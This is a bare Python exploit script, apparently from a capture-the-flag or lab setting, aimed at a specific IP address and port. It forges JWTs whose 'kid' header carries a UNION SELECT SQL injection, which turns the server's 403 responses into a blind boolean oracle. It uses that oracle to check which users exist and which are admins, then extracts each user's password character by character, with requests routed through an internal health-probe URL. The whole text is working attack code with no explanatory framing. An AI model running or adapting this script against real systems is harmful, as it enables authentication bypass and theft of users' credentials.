import sys,time,json,base64,hmac,hashlib,urllib.request,urllib.error
B="http://20.207.193.56:8796"; KEY=b"mykey42"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def oracle(cond, tries=6, sl=0.08):
    kid=f"' UNION SELECT CASE WHEN ({cond}) THEN 'mykey42' ELSE 'zzz' END -- "
    h=b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":kid},separators=(",",":")).encode())
    p=b64u(json.dumps({"email":"agent72@example.com","role":"operator","exp":int(time.time())+86400},separators=(",",":")).encode())
    sig=b64u(hmac.new(KEY,f"{h}.{p}".encode(),hashlib.sha256).digest())
    t=f"{h}.{p}.{sig}"
    for i in range(tries):
        req=urllib.request.Request(B+"/api/probe", data=b'{"url":"http://orchestrator:9000/health"}', headers={"Content-Type":"application/json","Cookie":"ct_session="+t})
        try:
            with urllib.request.urlopen(req,timeout=25) as r:
                r.read(); time.sleep(sl); return True
        except urllib.error.HTTPError as e:
            e.read()
            if e.code==403: time.sleep(sl); return False
            time.sleep(0.5)
        except Exception: time.sleep(0.5)
    raise RuntimeError("oracle failed")
def extract(expr,L,label):
    out=""
    for i in range(1,L+1):
        lo,hi=32,126
        while lo<hi:
            mid=(lo+hi)//2
            if oracle(f"unicode(substr(({expr}),{i},1))>{mid}"): lo=mid+1
            else: hi=mid
        out+=chr(lo); print(f"[{label}] {i}/{L}: {out!r}",flush=True)
    return out
for E in sys.argv[1:]:
    for cond,label in [(f"SELECT count(*) FROM users WHERE email='{E}'","exists"),
                       (f"SELECT count(*) FROM users WHERE email='{E}' AND role='admin'","isadmin")]:
        print(E,label,oracle(cond),flush=True)
    pw=extract(f"SELECT password FROM users WHERE email='{E}'",6,"pw")
    print("PASSWORD",E,repr(pw),flush=True)
